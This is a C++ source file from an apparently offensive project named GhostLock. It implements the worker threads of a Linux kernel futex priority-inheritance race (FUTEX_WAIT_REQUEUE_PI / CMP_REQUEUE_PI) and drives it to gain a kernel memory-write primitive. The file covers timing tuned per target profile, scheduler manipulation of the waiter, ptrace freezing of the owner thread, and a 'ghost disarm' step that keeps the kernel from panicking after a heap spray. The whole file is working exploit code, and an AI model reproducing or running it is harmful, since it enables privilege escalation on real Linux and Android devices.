/*
 * GhostLock — PI race worker threads and the per-write route entry.
 *
 * Split out of main.cpp; the statement order and log text are unchanged.
 */

#include "race/threads.hpp"

#if defined(GHOSTLOCK_ARM32)
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <poll.h>
#endif

#include "attack/ops.hpp"
#include "profile/model.h"
#include "route/route_controller.h"
#include "route/route_policy.hpp"
#include "session/exploit_session.hpp"

using namespace ghostlock;

namespace ghostlock::race {
    void *waiter_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
#if !defined(GHOSTLOCK_ARM32) || !defined(GHOSTLOCK_DIAG_MAIN_ROUTE)
        const memory::WriteRequest *request = race->request;
#endif
        support::disable_rseq_for_thread();
        int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
        race->waiter_tid.store(tid);
        if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0) != 0)
            pr_error("waiter lock chain errno=%d\n", errno);
        race->waiter_ready.store(1);
        while (!race->owner_started.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        struct timespec timeout;
        SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
        if (race->fast_repair.load()) {
            timeout.tv_nsec += 20000000L;
            if (timeout.tv_nsec >= 1000000000L) {
                timeout.tv_sec++;
                timeout.tv_nsec -= 1000000000L;
            }
        } else {
            uint64_t wait_ns =
                    static_cast<uint64_t>(session::g_exploit_session.profile.race_route_wait_ms()) * 1000000ULL;
            timeout.tv_sec += static_cast<time_t>(wait_ns / 1000000000ULL);
            timeout.tv_nsec += static_cast<long>(wait_ns % 1000000000ULL);
            if (timeout.tv_nsec >= 1000000000L) {
                timeout.tv_sec++;
                timeout.tv_nsec -= 1000000000L;
            }
        }
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_STACK_PROBE)
        route::multicast_stack_probe_begin();
#endif
        race->waiter_waiting.store(1);
        const long wait_ret = support::futex_op(
            &race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
            &race->target_futex, 0);
#if defined(GHOSTLOCK_ARM32)
        pr_info("ARM32 waiter tid=%d requeue_ret=%ld errno=%d wait=0x%x target=0x%x chain=0x%x\n",
                tid, wait_ret, errno, race->wait_futex, race->target_futex,
                race->chain_futex);
#else
        (void) wait_ret;
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_MAIN_ROUTE)
        while (!race->route_done.load())
            __asm__ volatile ("yield" ::: "memory");
#else
        route::RouteController controller;
        controller.init(race, &session::g_exploit_session.profile);
        race->route_status = controller.execute(request);
        if (controller.fallback_used) {
            pr_warning("TCP route cleanly failed; used Select Stack fallback\n");
        }
#endif
        if (route::route_needs_ghost_disarm(session::g_exploit_session.profile)) {
            /* remove_waiter() left this thread's pi_blocked_on pointing at the
         * reclaimed stack waiter. Force one final slow-path removal while the
         * stack frame is still alive, matching the 5.x multicast primitive's
         * disarm step. Without this, thread exit leaves a walkable dangling
         * ghost and the next mm_struct spray can panic the kernel. */
            uint32_t dummy_pi = 0x80000000U | static_cast<uint32_t>(getpid());
            struct timespec expired = {.tv_sec = 0, .tv_nsec = 0};
            errno = 0;
            long disarm = support::futex_op(&dummy_pi, FUTEX_LOCK_PI, 0, &expired, nullptr, 0);
            pr_info("mcast ghost disarm ret=%ld errno=%d\n", disarm, errno);
        }
        race->route_done.store(1);
        support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
        while (!race->owner_chain_done.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        return nullptr;
    }

    void *owner_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
        race->owner_tid.store(static_cast<int32_t>(syscall(SYS_gettid)));
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_SELF_CONSUME_AFFINITY)
        /* Keep PI cleanup off the stamp/self-consume CPU. The idle consumer
         * spins on this CPU during the short diagnostic trigger window. */
        kernel::pin_to_core(static_cast<size_t>(race->consumer_cpu));
        if (setpriority(PRIO_PROCESS, static_cast<id_t>(syscall(SYS_gettid)), 19) != 0)
            pr_warning("ARM32 diagnostic owner nice failed errno=%d\n", errno);
        pr_info("ARM32 diagnostic owner running on cpu=%d\n", sched_getcpu());
#endif
        long lock_target = support::futex_op(
            &race->target_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
        if (lock_target != 0) pr_error("owner lock target errno=%d\n", errno);
        while (!race->waiter_ready.load() &&
               !race->owner_stop.load())
            usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
        if (race->owner_stop.load()) {
            if (lock_target == 0)
                support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
            return nullptr;
        }
        race->owner_started.store(1);
        const long owner_chain_ret = support::futex_op(
            &race->chain_futex, FUTEX_LOCK_PI, 0, nullptr, nullptr, 0);
#if defined(GHOSTLOCK_ARM32)
        pr_info("ARM32 owner tid=%d lock_ret=%ld chain_ret=%ld target=0x%x\n",
                static_cast<int32_t>(syscall(SYS_gettid)), lock_target,
                owner_chain_ret, race->target_futex);
#else
        (void) owner_chain_ret;
#endif
        race->owner_chain_done.store(1);
        while (!race->owner_stop.load()) sleep(1);
        if (lock_target == 0)
            support::futex_op(&race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
        return nullptr;
    }

    void *consumer_thread(void *arg) {
        auto *race = static_cast<PiRace *>(arg);
        support::disable_rseq_for_thread();
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_WATCH_SAME_CPU)
        kernel::pin_to_core(static_cast<size_t>(race->main_cpu));
#else
        kernel::pin_to_core(static_cast<size_t>(race->consumer_cpu));
#endif
        pr_info("consumer thread running on cpu=%d\n", sched_getcpu());
#if defined(GHOSTLOCK_ARM32)
        pr_info("ARM32 consumer entry stop=%d go=%d\n",
                race->consumer_stop.load(), race->consumer_go.load());
#endif
        int32_t seen = 0;
        while (!race->consumer_stop.load()) {
            int32_t seq = race->consumer_go.load();
            if (seq == 0 || seq == seen) {
                __asm__ volatile (


                "yield"
                ::: "memory");
                continue;
            }
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_RESIDENT_SEQUENCE)
            __asm__ volatile ("yield" ::: "memory");
            continue;
#endif
            seen = seq;
#if defined(GHOSTLOCK_ARM32)
            pr_info("ARM32 consumer observed seq=%d tid=%d\n", seq,
                    race->waiter_tid.load());
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_ADJTIME_WALKSAFE)
            while (!race->consumer_stop.load() &&
                   race->consumer_go.load() == seq &&
                   race->consumer_sync.load() != 1)
                __asm__ volatile ("yield" ::: "memory");
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_WATCH_STAMP)
            if (seq == 1) {
                struct pollfd watch_poll = {
                    .fd = race->diagnostic_watch_fd.load(),
                    .events = POLLIN,
                    .revents = 0,
                };
                race->consumer_sync.store(1);
                const int poll_ret = poll(&watch_poll, 1, 500);
                if (poll_ret <= 0) {
                    pr_warning("ARM32 stamp watch poll ret=%d errno=%d\n",
                               poll_ret, errno);
                    race->consumer_sync.store(-1);
                    race->consumer_go.store(0);
                    continue;
                }
                uint64_t watch_count = 0;
                const ssize_t watch_read = read(
                    watch_poll.fd, &watch_count, sizeof(watch_count));
                pr_info("ARM32 stamp watch fired read=%zd count=%llu\n",
                        watch_read, static_cast<unsigned long long>(watch_count));
            }
#endif
            int32_t tid = race->waiter_tid.load();
            int32_t calls_this_seq = 0;
            while (!race->consumer_stop.load() &&
                   race->consumer_go.load() == seq) {
                uint32_t delay_usec = race->route_delay_usec.load();
                if (delay_usec > 0) usleep(static_cast<useconds_t>(delay_usec));
                for (uint32_t burst = 0;
                     burst < session::g_exploit_session.profile.select_consumer_burst_calls(); burst++) {
                    if (race->consumer_stop.load() ||
                        race->consumer_go.load() != seq)
                        break;
                    race->consumer_calls.fetch_add(1);
                    race->consumer_inflight.store(1);
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_ADJTIME_WALKSAFE)
                    std::atomic_thread_fence(std::memory_order_seq_cst);
                    if (race->consumer_stop.load() ||
                        race->consumer_go.load() != seq) {
                        race->consumer_inflight.store(0);
                        race->consumer_calls.fetch_sub(1);
                        break;
                    }
#endif
                    errno = 0;
                    /* rotate the nice every call; (calls%19)+1 is what makes
                 * sched_setattr succeed on 6.1 compact */
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_ADJTIME_WALKSAFE)
                    int32_t consumer_nice = 0;
#elif defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_PREARM_CONSUMER)
                    int32_t consumer_nice = 1;
#else
                    int32_t consumer_nice = session::g_exploit_session.profile.has_compact_waiter()
                                            ? (calls_this_seq % 19) + 1
                                            : kernel::PSELECT_CONSUMER_NICE;
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_ADJTIME_WALKSAFE)
                    long sched_ret = support::sched_setattr_clamp_tid(tid, consumer_nice);
#else
                    long sched_ret = support::sched_setattr_tid(tid, consumer_nice);
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_TWO_PHASE_RESTAMP)
                    consumer_nice = seq == 2 ? 2 : 1;
                    if (sched_ret != 0)
                        pr_warning("ARM32 diagnostic sched seq=%d ret=%ld errno=%d\n",
                                   seq, sched_ret, errno);
#else
                    if (sched_ret != 0) {
                        struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
                        long fret = support::futex_op(
                            &race->target_futex, FUTEX_LOCK_PI, 0, &ft, nullptr, 0);
                        if (fret == 0) {
                            support::futex_op(
                                &race->target_futex, FUTEX_UNLOCK_PI, 0, nullptr, nullptr, 0);
                            sched_ret = 0;
                        }
                    }
#endif
                    if (sched_ret == 0) race->consumer_success.fetch_add(1);
                    race->consumer_inflight.store(0);
                    calls_this_seq++;
#if !defined(GHOSTLOCK_ARM32) || !defined(GHOSTLOCK_DIAG_PREARM_CONSUMER)
                    if (static_cast<uint32_t>(calls_this_seq) >=
                        session::g_exploit_session.profile.select_consumer_max_calls()) {
                        race->consumer_go.store(0);
                        break;
                    }
#endif
                }
            }
        }
#if defined(GHOSTLOCK_ARM32)
        pr_info("ARM32 consumer exit stop=%d go=%d calls=%d success=%d\n",
                race->consumer_stop.load(), race->consumer_go.load(),
                race->consumer_calls.load(), race->consumer_success.load());
#endif
        return nullptr;
    }

    void reset_main_route_state(void) {
        int32_t fast_repair = session::g_exploit_session.race.fast_repair.load();
        if (!session::g_exploit_session.race.reset(
            fast_repair ? 5000 : session::g_exploit_session.profile.select_enter_delay_us(),
            config::runtime_config_snapshot().main_cpu,
            config::runtime_config_snapshot().consumer_cpu)) {
            support::fail_stop_dirty_race("reset with live PI workers", EBUSY);
        }
        session::g_exploit_session.race.fast_repair.store(fast_repair);
    }
} // namespace ghostlock::race

/* Wait for the parked waiter/owner pair, trigger the PI requeue and return the
 * route outcome once the waiter reported completion. The count/timeout policy
 * lives in outcome_with_counters() and TODO(pi-timeout-01). */
ghostlock::route::RouteStatus ghostlock::race::PiRace::run() noexcept {
    while (!waiter_waiting.load() || !owner_started.load())
        usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
    pr_info("[route] waiter parked; owner started\n");
#if defined(GHOSTLOCK_ARM32)
    pr_info("ARM32 requeue main tid=%d waiter tid=%d wait=0x%x target=0x%x chain=0x%x\n",
            static_cast<int32_t>(syscall(SYS_gettid)), waiter_tid.load(),
            wait_futex, target_futex, chain_futex);
#endif
    usleep(fast_repair.load()
               ? 5000
               : session::g_exploit_session.profile.race_setup_settle_us());
    errno = 0;
    long rq = support::futex_op(&wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                reinterpret_cast<void *>(1),
                                &target_futex, 0);
    pr_info("[route] CMP_REQUEUE_PI ret=%ld errno=%d; waiting route_done\n",
            rq, errno);
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_MAIN_ROUTE)
    usleep(50000);
    route::RouteController main_controller;
    main_controller.init(this, &session::g_exploit_session.profile);
    route_status = main_controller.execute(request);
    route_done.store(1);
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_RESIDENT_SEQUENCE)
    while (consumer_sync.load() == 0 && !route_done.load())
        __asm__ volatile ("yield" ::: "memory");
    if (consumer_sync.load() == 1) {
        struct sched_param initial_param = {.sched_priority = 0};
        const long initial_adjust = syscall(
            SYS_sched_setscheduler, waiter_tid.load(), SCHED_BATCH,
            &initial_param);
        pr_info("ARM32 resident main initial adjust=%ld errno=%d\n",
                initial_adjust, errno);
        consumer_go.store(1);
    }
    while (consumer_sync.load() == 1 && !route_done.load())
        __asm__ volatile ("yield" ::: "memory");
    if (consumer_sync.load() == 2) {
        struct sched_param write_param = {.sched_priority = 0};
        const long write_adjust = syscall(
            SYS_sched_setscheduler, waiter_tid.load(), SCHED_NORMAL,
            &write_param);
        pr_info("ARM32 resident main write adjust=%ld errno=%d\n",
                write_adjust, errno);
        if (write_adjust == 0) consumer_success.store(1);
        consumer_go.store(2);
    }
#endif
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_FREEZE_OWNER)
    const int32_t frozen_owner = owner_tid.load();
    if (ptrace(PTRACE_ATTACH, frozen_owner, nullptr, nullptr) != 0) {
        pr_error("ARM32 owner ptrace attach failed tid=%d errno=%d\n",
                 frozen_owner, errno);
        return route::RouteStatus{
            .code = route::ROUTE_DIRTY_FAILURE,
            .step = 20,
            .error_number = errno,
        };
    }
    int owner_wait_status = 0;
    const pid_t waited = waitpid(frozen_owner, &owner_wait_status, WUNTRACED | __WALL);
    if (waited != frozen_owner || !WIFSTOPPED(owner_wait_status)) {
        pr_error("ARM32 owner ptrace stop failed tid=%d waited=%d status=%d errno=%d\n",
                 frozen_owner, waited, owner_wait_status, errno);
        return route::RouteStatus{
            .code = route::ROUTE_DIRTY_FAILURE,
            .step = 20,
            .error_number = errno ? errno : EIO,
        };
    }
    pr_info("ARM32 owner frozen tid=%d status=%d\n",
            frozen_owner, owner_wait_status);
#endif
    /* TODO(pi-timeout-01): This wait has no deadline. A route that stalls in
     * the race window (observed when the Shizuku log pipe applied
     * backpressure) parks the process forever and the corrupted PI chain is
     * never disarmed. Bound the wait from profile::TargetProfile.execution and map a
     * timeout to ROUTE_DIRTY_FAILURE instead of looping indefinitely. */
    struct timespec wait_started{};
    SYSCHK(clock_gettime(CLOCK_MONOTONIC, &wait_started));
    const double timeout_ms = static_cast<double>(
        session::g_exploit_session.profile.race_route_done_timeout_ms());
    while (!route_done.load()) {
        if (runtime_time::runtime_elapsed_ms(&wait_started) >= timeout_ms) {
            return route::RouteStatus{
                .code = route::ROUTE_DIRTY_FAILURE,
                .step = 21,
                .error_number = ETIMEDOUT,
            };
        }
        usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
    }
    const route::RouteStatus status = route_status;
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_FREEZE_OWNER)
    if (ptrace(PTRACE_DETACH, frozen_owner, nullptr, nullptr) != 0) {
        pr_error("ARM32 owner ptrace detach failed tid=%d errno=%d\n",
                 frozen_owner, errno);
        return route::RouteStatus{
            .code = route::ROUTE_DIRTY_FAILURE,
            .step = 22,
            .error_number = errno,
        };
    }
    pr_info("ARM32 owner detached tid=%d\n", frozen_owner);
#endif
    const int32_t calls = consumer_calls.load();
    const int32_t success = consumer_success.load();
    pr_info("[route] route_done status=%d clean=%d/%d step=%d errno=%d "
            "calls=%d success=%d\n", status.code, status.userspace_clean,
            status.kernel_disarmed, status.step, status.error_number,
            calls, success);
    return outcome_with_counters(status, calls, success);
}

namespace ghostlock::race {
    /* Create, synchronize, stop and join one explicitly owned PI race. */
    Status run_main_route_threads(const memory::WriteRequest &request) {
#if defined(GHOSTLOCK_ARM32)
        bool pair_ready = false;
        for (int32_t wait = 0; wait < 100; ++wait) {
            kernel::reset_cpu_pin();
            if (config::refresh_arm32_cpu_pair() == 0) {
                pair_ready = true;
                break;
            }
            usleep(10000);
        }
        if (!pair_ready) {
            pr_warning("ARM32 route has fewer than two allowed CPUs\n");
            return 0;
        }
        kernel::pin_to_core(static_cast<size_t>(
            config::runtime_config_snapshot().main_cpu));
#endif
        reset_main_route_state();
        pr_info("[route] creating waiter/owner/consumer\n");
        int32_t error = session::g_exploit_session.race.start_threads(
            waiter_thread, owner_thread, consumer_thread, &request);
        if (error) {
            if (session::g_exploit_session.race.route_status.code ==
                route::ROUTE_DIRTY_FAILURE) {
                support::fail_stop_dirty_race(
                    "partial PI worker startup cleanup", error);
            }
            session::g_exploit_session.race.route_status = route::RouteStatus{
                .code = route::ROUTE_DIRTY_FAILURE,
                .step = 20,
                .error_number = error,
            };
            pr_warning("PI race thread creation failed errno=%d\n", error);
            return 0;
        }
        route::RouteStatus status = session::g_exploit_session.race.run();
        if (status.code == route::ROUTE_DIRTY_FAILURE) {
            support::fail_stop_dirty_race("route_done deadline", status.error_number);
        }
        session::g_exploit_session.race.request_stop();
        const int32_t join_error = session::g_exploit_session.race.join();
        if (join_error != 0) {
            support::fail_stop_dirty_race("PI worker join", join_error);
        }
        pr_info("[route] threads joined\n");
        return status.code == route::ROUTE_OK;
    }
} // namespace ghostlock::race
